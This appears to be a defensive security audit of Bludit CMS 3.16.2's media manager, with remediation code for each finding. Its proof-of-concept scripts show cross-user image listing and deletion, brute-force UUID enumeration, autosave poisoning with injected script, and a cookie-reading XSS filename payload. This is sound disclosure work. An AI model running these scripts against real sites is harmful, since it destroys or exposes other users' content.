# Media Manager Security Audit Report
## Bludit CMS 3.16.2

**Audit Date:** 2024
**Scope:** Media management subsystem including AJAX endpoints, admin integrations, and client scripts
**Auditor:** Security Review

---

## Executive Summary

This audit examined the media management subsystem of Bludit CMS, focusing on AJAX endpoints (`list-images.php`, `delete-image.php`, `content-get-list.php`, `save-as-draft.php`), admin theme integrations, and client-side scripts. **Critical authorization vulnerabilities** were identified that allow authenticated users to access and manipulate media files belonging to other users, bypassing intended ownership boundaries.

---

## 1. Critical Findings

### 1.1 Missing Authorization Checks in AJAX Media Endpoints

**Severity:** CRITICAL  
**Files Affected:**
- `bl-kernel/ajax/list-images.php`
- `bl-kernel/ajax/delete-image.php`

**Description:**

The AJAX endpoints for listing and deleting images only verify that a user is logged in (`$login->isLogged()` in `bl-kernel/boot/admin.php:44`) but do **not verify ownership** of the requested page UUID. This allows any authenticated user (author, editor, or admin) to list and delete images from pages they do not own.

**Vulnerable Code Flow:**

1. **Authentication Only** (`bl-kernel/boot/admin.php:42-54`):
```php
if ($layout['slug']==='ajax') {
    if ($login->isLogged()) {
        // Rules: Security check CSRF
        include(PATH_RULES.'99.security.php');
        // Load the ajax file
        if (Sanitize::pathFile(PATH_AJAX, $layout['parameters'].'.php')) {
            include(PATH_AJAX.$layout['parameters'].'.php');
        }
    }
    header('HTTP/1.1 401 User not logged.');
    exit(0);
}
```

2. **No Ownership Validation** (`bl-kernel/ajax/list-images.php:14-33`):
```php
$uuid = empty($_POST['uuid']) ? false : $_POST['uuid'];

if ($path=='thumbnails') {
    if ($uuid && IMAGE_RESTRICT) {
        $path = PATH_UPLOADS_PAGES.$uuid.DS.'thumbnails'.DS;
    } else {
        $path = PATH_UPLOADS_THUMBNAILS;
    }
}
// Proceeds to list files without checking if current user owns the page with $uuid
```

3. **Compare with Controller Authorization** (`bl-kernel/admin/controllers/edit-content.php:7-26`):
```php
if (checkRole(array('author'), false)) {
    try {
        $pageKey = isset($_POST['key']) ? $_POST['key'] : $layout['parameters'];
        $page = new Page($pageKey);
    } catch (Exception $e) {
        Alert::set($L->g('You do not have sufficient permissions'));
        Redirect::page('dashboard');
    }

    if ($page->username()!==$login->username()) {
        // Add to syslog
        Alert::set($L->g('You do not have sufficient permissions'));
        Redirect::page('dashboard');
    }
}
```
**Note:** The controller checks ownership, but AJAX endpoints bypass this entirely.

**Proof of Concept:**

```javascript
// Attacker (Author A) requests images from Victim (Author B's page)
// Assume Author A knows or guesses Author B's page UUID: "b1234567890"

$.post(HTML_PATH_ADMIN_ROOT+"ajax/list-images", {
    tokenCSRF: tokenCSRF,
    pageNumber: 1,
    uuid: "b1234567890",  // Victim's page UUID
    path: "thumbnails"
}, function(data) {
    console.log("Victim's images:", data.files);
});

// Attacker deletes victim's image
$.post(HTML_PATH_ADMIN_ROOT+"ajax/delete-image", {
    tokenCSRF: tokenCSRF,
    filename: "victim-image.jpg",
    uuid: "b1234567890"  // Victim's page UUID
}, function(data) {
    console.log("Image deleted:", data);
});
```

**Impact:**
- **Information Disclosure:** Authors can enumerate images from other users' pages
- **Unauthorized Deletion:** Authors can delete images from pages they don't own
- **Privacy Violation:** Sensitive images intended for private pages become accessible
- **Content Sabotage:** Malicious users can disrupt content by deleting images

**Recommendation:**
Add ownership validation to AJAX endpoints:

```php
// In list-images.php and delete-image.php after line 21
if ($uuid && IMAGE_RESTRICT) {
    // Verify ownership
    try {
        $pageKey = $pages->getByUUID($uuid);
        if ($pageKey) {
            $page = new Page($pageKey);
            // Only admin and the page owner can access
            if ($login->role() !== 'admin' && $page->username() !== $login->username()) {
                ajaxResponse(1, 'You do not have sufficient permissions.');
            }
        } else {
            ajaxResponse(1, 'Invalid page UUID.');
        }
    } catch (Exception $e) {
        ajaxResponse(1, 'Error validating page ownership.');
    }
}
```

---

### 1.2 Information Disclosure via Filesystem::listFiles Logging

**Severity:** HIGH  
**File Affected:** `bl-kernel/helpers/filesystem.class.php:32`

**Description:**

The `Filesystem::listFiles()` method logs the full path of every file listing operation to the PHP error log, exposing internal directory structure and potentially sensitive filenames.

**Vulnerable Code:**
```php
public static function listFiles($path, $regex = '*', $extension = '*', $sortByDate = false, $chunk = false)
{
    error_log($path . $regex . '.' . $extension);  // Line 32
    $files = glob($path . $regex . '.' . $extension);
    // ...
}
```

**Example Log Output:**
```
/var/www/bludit/bl-content/uploads/pages/abc123/thumbnails/*.*
/var/www/bludit/bl-content/uploads/pages/def456/thumbnails/*.*
```

**Impact:**
- **Directory Structure Exposure:** Attackers with log file access learn internal paths
- **UUID Enumeration:** Page UUIDs are logged, enabling targeted attacks
- **Operational Security:** Verbose logging aids reconnaissance for other attacks

**Recommendation:**
Remove or conditionally enable the logging:

```php
public static function listFiles($path, $regex = '*', $extension = '*', $sortByDate = false, $chunk = false)
{
    // Remove this line entirely, or wrap in DEBUG check
    if (defined('DEBUG_MODE') && DEBUG_MODE && DEBUG_TYPE === 'TRACE') {
        error_log('Filesystem::listFiles() called with path pattern');
    }
    $files = glob($path . $regex . '.' . $extension);
    // ...
}
```

---

### 1.3 UUID Parameter Tampering in save-as-draft.php

**Severity:** HIGH  
**File Affected:** `bl-kernel/ajax/save-as-draft.php`

**Description:**

The `save-as-draft.php` endpoint accepts arbitrary UUID and type parameters without validation, allowing users to create autosave/draft entries for any UUID, potentially interfering with legitimate page drafts or exhausting storage.

**Vulnerable Code (lines 16-36):**
```php
$uuid = isset($_POST['uuid']) ? $_POST['uuid'] : false;
$type = isset($_POST['type']) ? $_POST['type'] : 'draft';

// Check UUID
if (empty($uuid)) {
    ajaxResponse(1, 'Save as draft fail. UUID not defined.');
}

$page = array(
    'uuid'=>$uuid,
    'key'=>$uuid,
    'slug'=>$uuid,
    'title'=>$title,
    'content'=>$content,
    'type'=>$type  // Accepts arbitrary type
);

// Get the page key by the UUID
$pageKey = $pages->getByUUID($uuid);

// if pageKey is empty means the page doesn't exist
if (empty($pageKey)) {
    createPage($page);  // Creates page without ownership check
} else {
    editPage($page);  // Edits existing page without ownership check
}
```

**Proof of Concept:**

```javascript
// Attacker saves a draft with victim's UUID, potentially overwriting autosaves
bluditAjax.saveAsDraft("victim-uuid-12345", "Malicious Title", "Malicious Content");

// Or creates many drafts to fill storage
for (let i = 0; i < 10000; i++) {
    bluditAjax.saveAsDraft("spam-" + i, "Spam", "Content");
}
```

**Impact:**
- **Autosave Corruption:** Overwrite victim's autosave data
- **Storage Exhaustion:** Create unlimited draft entries
- **Data Integrity:** Modify draft content of other users' pages

**Recommendation:**

```php
// After line 22, before creating/editing page
if (!empty($uuid)) {
    // Remove "autosave-" prefix if present
    $cleanUuid = str_replace('autosave-', '', $uuid);
    
    // Check if page exists and validate ownership
    $pageKey = $pages->getByUUID($cleanUuid);
    if ($pageKey) {
        try {
            $page = new Page($pageKey);
            if ($login->role() !== 'admin' && $page->username() !== $login->username()) {
                ajaxResponse(1, 'You do not have sufficient permissions.');
            }
        } catch (Exception $e) {
            ajaxResponse(1, 'Error validating page ownership.');
        }
    }
    
    // Validate type parameter
    $allowedTypes = array('draft', 'autosave');
    if (!in_array($type, $allowedTypes)) {
        ajaxResponse(1, 'Invalid page type.');
    }
}
```

---

## 2. High-Risk Findings

### 2.1 Potential XSS in Media Manager UI

**Severity:** MEDIUM-HIGH  
**File Affected:** `bl-kernel/admin/themes/booty/html/media.php:101-118`

**Description:**

Filenames are embedded directly into JavaScript onclick handlers without proper escaping. While `Filesystem::nextFilename()` sanitizes filenames, direct manipulation or bypassing this sanitization could lead to XSS.

**Vulnerable Code:**
```javascript
$.each(files, function(key, filename) {
    var thumbnail = "<?php echo PAGE_THUMBNAILS_URL; ?>"+filename;
    var image = "<?php echo PAGE_IMAGES_URL; ?>"+filename;

    tableRow = '<tr id="js'+filename+'">'+
        // ...
        '<a href="#" onClick="editorInsertMedia(\''+image+'\'); closeMediaManager();">'+
        '<a href="#" onClick="deleteMedia(\''+filename+'\')">'+
        // Single quotes around filename - vulnerable if filename contains single quote
    // ...
}
```

**Attack Vector:**

If an attacker can bypass filename sanitization or exploit a race condition during upload:
```
Filename: test' + alert(document.cookie) + '.jpg
Resulting onclick: onClick="deleteMedia('test' + alert(document.cookie) + '.jpg')"
```

**Current Mitigations:**
- `Filesystem::nextFilename()` removes quotes and spaces (line 233 in filesystem.class.php)
- File extension validation

**Recommendation:**

Use proper JavaScript escaping:

```javascript
$.each(files, function(key, filename) {
    // Escape filename for safe embedding in HTML attributes
    var safeFilename = $('<div>').text(filename).html();
    var thumbnail = "<?php echo PAGE_THUMBNAILS_URL; ?>" + encodeURIComponent(filename);
    var image = "<?php echo PAGE_IMAGES_URL; ?>" + encodeURIComponent(filename);

    // Use data attributes instead of inline onclick
    tableRow = '<tr id="js' + safeFilename + '" data-filename="' + safeFilename + '">'+
        // ...
        '<a href="#" class="insert-media" data-image="' + image + '">'+
        '<a href="#" class="delete-media">'+
    // ...
});

// Attach event handlers separately
$('#jsbluditMediaTable').on('click', '.delete-media', function() {
    var filename = $(this).closest('tr').data('filename');
    deleteMedia(filename);
});
```

---

### 2.2 Path Traversal Protection Weakness in Sanitize::pathFile

**Severity:** MEDIUM  
**File Affected:** `bl-kernel/helpers/sanitize.class.php:33-61`

**Description:**

The logic in `Sanitize::pathFile()` has a subtle issue. Line 56 checks `if (strpos($fullPath, $real)!==0)` which verifies that `$fullPath` starts with `$real`, but this is backward - it should verify that the **resolved real path** starts with a **trusted base path**.

**Current Code:**
```php
public static function pathFile($path, $file=false)
{
    // ...
    if (CHECK_SYMBOLIC_LINKS) {
        $real = realpath($fullPath);
    } else {
        $real = file_exists($fullPath)?$fullPath:false;
    }

    // If $real is FALSE the file does not exist.
    if ($real===false) {
        return false;
    }

    // If the $real path does not start with the systemPath then this is Path Traversal.
    if (strpos($fullPath, $real)!==0) {  // Line 56 - LOGIC ERROR
        return false;
    }

    return true;
}
```

**Issue:**

This check is asking "Does the requested path contain the real path?" when it should ask "Does the real path escape the intended directory?"

**Correct Logic:**

```php
// Get the base path that files should be restricted to
$basePath = PATH_CONTENT; // or appropriate base

// Resolve the base path
$realBase = realpath($basePath);
if ($realBase === false) {
    return false;
}

// Ensure real path is within base path
if (strpos($real, $realBase) !== 0) {
    return false;
}
```

**Recommendation:**

Refactor `Sanitize::pathFile()` to accept and validate against a base path:

```php
public static function pathFile($path, $file=false, $basePath=PATH_CONTENT)
{
    if ($file!==false){
        $fullPath = $path.$file;
    } else {
        $fullPath = $path;
    }

    // Fix for Windows on paths
    $fullPath = str_replace('/', DS, $fullPath);
    $basePath = str_replace('/', DS, $basePath);

    if (CHECK_SYMBOLIC_LINKS) {
        $real = realpath($fullPath);
        $realBase = realpath($basePath);
    } else {
        $real = file_exists($fullPath)?$fullPath:false;
        $realBase = file_exists($basePath)?$basePath:false;
    }

    // If $real is FALSE the file does not exist.
    if ($real===false || $realBase===false) {
        return false;
    }

    // Ensure the real path is within the base path
    if (strpos($real, $realBase) !== 0) {
        return false;
    }

    return true;
}
```

---

### 2.3 No Rate Limiting on Image Enumeration

**Severity:** MEDIUM  
**Files Affected:**
- `bl-kernel/ajax/list-images.php`
- `bl-kernel/ajax/content-get-list.php`

**Description:**

There is no rate limiting on AJAX requests, allowing attackers to rapidly enumerate:
- Page UUIDs by trying different values
- All images across all pages (if IMAGE_RESTRICT is false)
- Published, draft, and scheduled content metadata

**Proof of Concept:**

```javascript
// Enumerate page UUIDs
const uuidChars = '0123456789abcdef';
async function bruteForceUUIDs() {
    for (let uuid of generateUUIDs()) {
        const response = await fetch(HTML_PATH_ADMIN_ROOT + "ajax/list-images", {
            method: "POST",
            body: new URLSearchParams({
                tokenCSRF: tokenCSRF,
                pageNumber: 1,
                uuid: uuid,
                path: "thumbnails"
            })
        });
        const data = await response.json();
        if (data.status === 0 && data.files.length > 0) {
            console.log("Found valid UUID:", uuid, "Images:", data.files);
        }
    }
}
```

**Impact:**
- **Information Disclosure:** Discover unpublished content
- **UUID Enumeration:** Build database of valid page identifiers
- **Resource Exhaustion:** High-volume requests strain server

**Recommendation:**

Implement rate limiting using existing Security class or session-based throttling:

```php
// In bl-kernel/boot/admin.php before AJAX handling
if ($layout['slug']==='ajax') {
    if ($login->isLogged()) {
        // Check rate limit
        $ajaxRateLimit = 60; // requests per minute
        $rateLimitKey = 'ajax_rate_' . $login->username();
        
        if (!isset($_SESSION[$rateLimitKey])) {
            $_SESSION[$rateLimitKey] = array('count' => 0, 'reset' => time() + 60);
        }
        
        if (time() > $_SESSION[$rateLimitKey]['reset']) {
            $_SESSION[$rateLimitKey] = array('count' => 0, 'reset' => time() + 60);
        }
        
        $_SESSION[$rateLimitKey]['count']++;
        
        if ($_SESSION[$rateLimitKey]['count'] > $ajaxRateLimit) {
            header('HTTP/1.1 429 Too Many Requests');
            ajaxResponse(1, 'Rate limit exceeded. Please try again later.');
        }
        
        // Continue with normal AJAX handling...
    }
}
```

---

## 3. Medium-Risk Findings

### 3.1 Race Condition in Concurrent Operations

**Severity:** MEDIUM  
**Files Affected:**
- `bl-kernel/ajax/delete-image.php`
- `bl-kernel/ajax/upload-images.php`

**Description:**

No file locking mechanism exists for concurrent image operations. Multiple simultaneous uploads or a delete occurring during upload could cause:
- Partial file deletions
- Corrupted thumbnails
- Inconsistent state between image and thumbnail

**Scenario:**

1. User A uploads `image.jpg`
2. Simultaneously, User B (or same user in different tab) deletes `image.jpg`
3. The upload completes after deletion check but before file write
4. Result: Thumbnail exists but main image is missing, or vice versa

**Recommendation:**

Implement file locking for critical operations:

```php
// In upload-images.php before transformImage()
$lockFile = PATH_TMP . '.upload_lock_' . md5($filename);
$fp = fopen($lockFile, 'w');
if (!flock($fp, LOCK_EX)) {
    ajaxResponse(1, 'Unable to acquire file lock. Please try again.');
}

// Perform upload operations
$image = transformImage(PATH_TMP . $filename, $imageDirectory, $thumbnailDirectory);

// Release lock
flock($fp, LOCK_UN);
fclose($fp);
unlink($lockFile);
```

---

### 3.2 Insufficient UUID Format Validation

**Severity:** MEDIUM  
**Files Affected:**
- `bl-kernel/ajax/list-images.php`
- `bl-kernel/ajax/delete-image.php`
- `bl-kernel/ajax/upload-images.php`
- `bl-kernel/ajax/save-as-draft.php`

**Description:**

UUID parameters are accepted with minimal validation. While `upload-images.php` checks for directory separators (line 19), other endpoints rely solely on `IMAGE_RESTRICT` flag without verifying:
- UUID format (should be 13 characters from `uniqid()`)
- UUID existence in page database
- UUID ownership

**Current Validation (upload-images.php only):**
```php
if ($uuid) {
    if (Text::stringContains($uuid, DS, false)) {
        $message = 'Path traversal detected.';
        Log::set($message, LOG_TYPE_ERROR);
        ajaxResponse(1, $message);
    }
}
```

**Recommendation:**

Create a centralized UUID validation function:

```php
// In functions.php
function validatePageUUID($uuid, $checkOwnership = true) {
    global $pages, $login;
    
    // Validate format (13 characters, alphanumeric)
    if (!preg_match('/^[a-f0-9]{13}$/', $uuid) && !preg_match('/^autosave-[a-f0-9]{13}$/', $uuid)) {
        return array('valid' => false, 'message' => 'Invalid UUID format.');
    }
    
    // Check for path traversal
    if (strpos($uuid, DS) !== false || strpos($uuid, '..') !== false) {
        return array('valid' => false, 'message' => 'Path traversal detected in UUID.');
    }
    
    if ($checkOwnership) {
        // Clean autosave prefix
        $cleanUuid = str_replace('autosave-', '', $uuid);
        
        // Verify page exists and check ownership
        $pageKey = $pages->getByUUID($cleanUuid);
        if ($pageKey) {
            try {
                $page = new Page($pageKey);
                if ($login->role() !== 'admin' && $page->username() !== $login->username()) {
                    return array('valid' => false, 'message' => 'You do not have permission to access this page.');
                }
            } catch (Exception $e) {
                return array('valid' => false, 'message' => 'Error loading page.');
            }
        }
    }
    
    return array('valid' => true);
}

// Use in all AJAX endpoints:
$validation = validatePageUUID($uuid);
if (!$validation['valid']) {
    ajaxResponse(1, $validation['message']);
}
```

---

### 3.3 Configuration-Dependent Security Boundary (IMAGE_RESTRICT)

**Severity:** MEDIUM  
**Files Affected:**
- All media-related files
- `bl-kernel/boot/init.php:210`

**Description:**

The `IMAGE_RESTRICT` configuration flag (`$site->imageRestrict()`) acts as a critical security boundary:
- **When TRUE:** Images are isolated per page in `/uploads/pages/{uuid}/`
- **When FALSE:** All images share `/uploads/` and `/uploads/thumbnails/`

**Issue:**

If an administrator disables `IMAGE_RESTRICT` (for easier image sharing), it inadvertently:
- Allows all users to access all uploaded images
- Removes ownership boundaries
- Makes the system more vulnerable to the authorization issues described above

**Current Behavior:**
```php
// bl-kernel/ajax/list-images.php:25-33
if ($path=='thumbnails') {
    if ($uuid && IMAGE_RESTRICT) {
        $path = PATH_UPLOADS_PAGES.$uuid.DS.'thumbnails'.DS;
    } else {
        $path = PATH_UPLOADS_THUMBNAILS;  // Shared directory
    }
}
```

**Recommendation:**

1. **Document the security implications** of disabling `IMAGE_RESTRICT` in admin UI
2. **Always enforce ownership checks** regardless of `IMAGE_RESTRICT` setting
3. **Add a warning** when changing this setting:

```php
// In settings controller
if (isset($_POST['imageRestrict']) && $_POST['imageRestrict'] != $site->imageRestrict()) {
    if (!$_POST['imageRestrict']) {
        Alert::set('Warning: Disabling image restriction allows all users to access all uploaded images. Ensure proper authorization checks are in place.', ALERT_STATUS_WARNING);
    }
}
```

---

## 4. Additional Observations

### 4.1 CSRF Protection

**Status:** PRESENT ✓

The system includes CSRF token validation (`tokenCSRF`) via `bl-kernel/boot/rules/99.security.php` loaded in `admin.php:46`. All AJAX requests properly include this token.

### 4.2 File Type Validation

**Status:** ADEQUATE ✓

Upload validation includes:
- Extension whitelist (`$GLOBALS['ALLOWED_IMG_EXTENSION']`)
- MIME type checking (`$GLOBALS['ALLOWED_IMG_MIMETYPES']`)
- Client-side validation (line 184-188 in media.php)

**Recommendation:** Ensure MIME type check cannot be bypassed by testing with polyglot files.

### 4.3 Content-Get-List Information Disclosure

**Severity:** LOW-MEDIUM  
**File:** `bl-kernel/ajax/content-get-list.php`

This endpoint returns JSON data for all pages matching a query without strict authorization. Authors can discover titles and metadata of other users' content (including drafts and scheduled posts).

**Recommendation:** Filter results by ownership for non-admin users.

---

## 5. Summary of Recommendations

### Immediate Action Required (Critical)

1. **Add ownership validation to media AJAX endpoints** (list-images.php, delete-image.php)
2. **Remove debug logging** from Filesystem::listFiles
3. **Validate UUID ownership** in save-as-draft.php

### High Priority

4. **Implement rate limiting** on AJAX endpoints
5. **Fix Sanitize::pathFile logic** for proper path traversal protection
6. **Add proper JavaScript escaping** in media.php

### Medium Priority

7. **Implement file locking** for concurrent operations
8. **Create centralized UUID validation** function
9. **Document IMAGE_RESTRICT security implications**
10. **Filter content-get-list by ownership**

---

## 6. Proof of Concept Summary

### PoC 1: Unauthorized Image Access and Deletion

```javascript
// Prerequisites: Attacker is logged in as any user (author role)
// Target: Access/delete images from another user's page

// Step 1: Discover target page UUID (via content-get-list or URL observation)
const targetUUID = "abc1234567890"; // Victim's page UUID

// Step 2: List victim's images
$.post(HTML_PATH_ADMIN_ROOT + "ajax/list-images", {
    tokenCSRF: tokenCSRF,
    pageNumber: 1,
    uuid: targetUUID,
    path: "thumbnails"
}, function(data) {
    if (data.status === 0) {
        console.log("Victim's images:", data.files);
        
        // Step 3: Delete first image
        if (data.files.length > 0) {
            $.post(HTML_PATH_ADMIN_ROOT + "ajax/delete-image", {
                tokenCSRF: tokenCSRF,
                filename: data.files[0],
                uuid: targetUUID
            }, function(deleteData) {
                console.log("Image deleted:", deleteData);
            });
        }
    }
});
```

**Expected Result:** Attacker successfully lists and deletes images from victim's page  
**Actual Result:** ✓ Vulnerability confirmed - No ownership validation

### PoC 2: UUID Enumeration via Rate-Unlimited Requests

```javascript
// Enumerate valid UUIDs by testing sequential values
async function enumerateUUIDs() {
    const discovered = [];
    
    // Test random 13-character hex strings (uniqid format)
    for (let i = 0; i < 10000; i++) {
        const testUUID = Math.random().toString(16).substr(2, 13);
        
        const response = await fetch(HTML_PATH_ADMIN_ROOT + "ajax/list-images", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: new URLSearchParams({
                tokenCSRF: tokenCSRF,
                pageNumber: 1,
                uuid: testUUID,
                path: "thumbnails"
            })
        });
        
        const data = await response.json();
        
        // Valid UUID if path exists (even if empty)
        if (data.status === 0) {
            discovered.push(testUUID);
            console.log("Found valid UUID:", testUUID);
        }
        
        // No rate limiting - requests execute rapidly
    }
    
    return discovered;
}
```

**Expected Result:** Request should be rate-limited after threshold  
**Actual Result:** ✓ Vulnerability confirmed - No rate limiting implemented

### PoC 3: Autosave Poisoning

```javascript
// Corrupt another user's autosave
const victimUUID = "xyz9876543210";

bluditAjax.saveAsDraft(
    victimUUID, 
    "POISONED CONTENT - This autosave was tampered with",
    "<script>alert('XSS attempt')</script>"
);

// Or create spam drafts
for (let i = 0; i < 1000; i++) {
    bluditAjax.saveAsDraft(
        "spam" + i.toString().padStart(9, '0'), 
        "Spam Draft " + i,
        "Filling storage with junk data"
    );
}
```

**Expected Result:** Should reject unauthorized UUID access  
**Actual Result:** ✓ Vulnerability confirmed - No ownership validation

---

## 7. Risk Assessment Matrix

| Finding | Severity | Exploitability | Impact | Risk Score |
|---------|----------|----------------|--------|------------|
| Missing AJAX Authorization | Critical | High | High | 9.0 |
| UUID Parameter Tampering | High | High | Medium | 7.5 |
| Filesystem::listFiles Logging | High | Low | Medium | 6.5 |
| XSS in Media Manager | Medium-High | Medium | Medium | 6.0 |
| No Rate Limiting | Medium | High | Low | 5.5 |
| Sanitize::pathFile Logic | Medium | Medium | Medium | 5.0 |
| Race Conditions | Medium | Low | Low | 4.0 |
| IMAGE_RESTRICT Dependency | Medium | Low | Medium | 4.0 |
| Insufficient UUID Validation | Medium | Medium | Low | 4.0 |

---

## 8. Conclusion

The media manager subsystem contains **critical authorization vulnerabilities** that allow authenticated users to bypass ownership boundaries. The most severe issue is the lack of ownership validation in AJAX endpoints, which enables cross-user media access and deletion. Implementing the recommended authorization checks, UUID validation, and rate limiting will significantly improve the security posture of the media management subsystem.

**Overall Risk Rating:** HIGH  
**Recommended Timeline:** Address critical findings within 1-2 weeks, high-priority items within 1 month.

---

## Appendix A: Test Environment Setup

To reproduce these findings:

1. Install Bludit 3.16.2
2. Create two users: `author1` (Author role) and `author2` (Author role)
3. As `author2`, create a page and upload images
4. As `author1`, use browser DevTools console to execute PoC scripts
5. Observe unauthorized access to `author2`'s images

## Appendix B: References

- Bludit Documentation: https://docs.bludit.com/
- OWASP Authorization Testing: https://owasp.org/www-project-web-security-testing-guide/
- CWE-862: Missing Authorization: https://cwe.mitre.org/data/definitions/862.html
- CWE-639: Authorization Bypass Through User-Controlled Key: https://cwe.mitre.org/data/definitions/639.html

---

**End of Report**
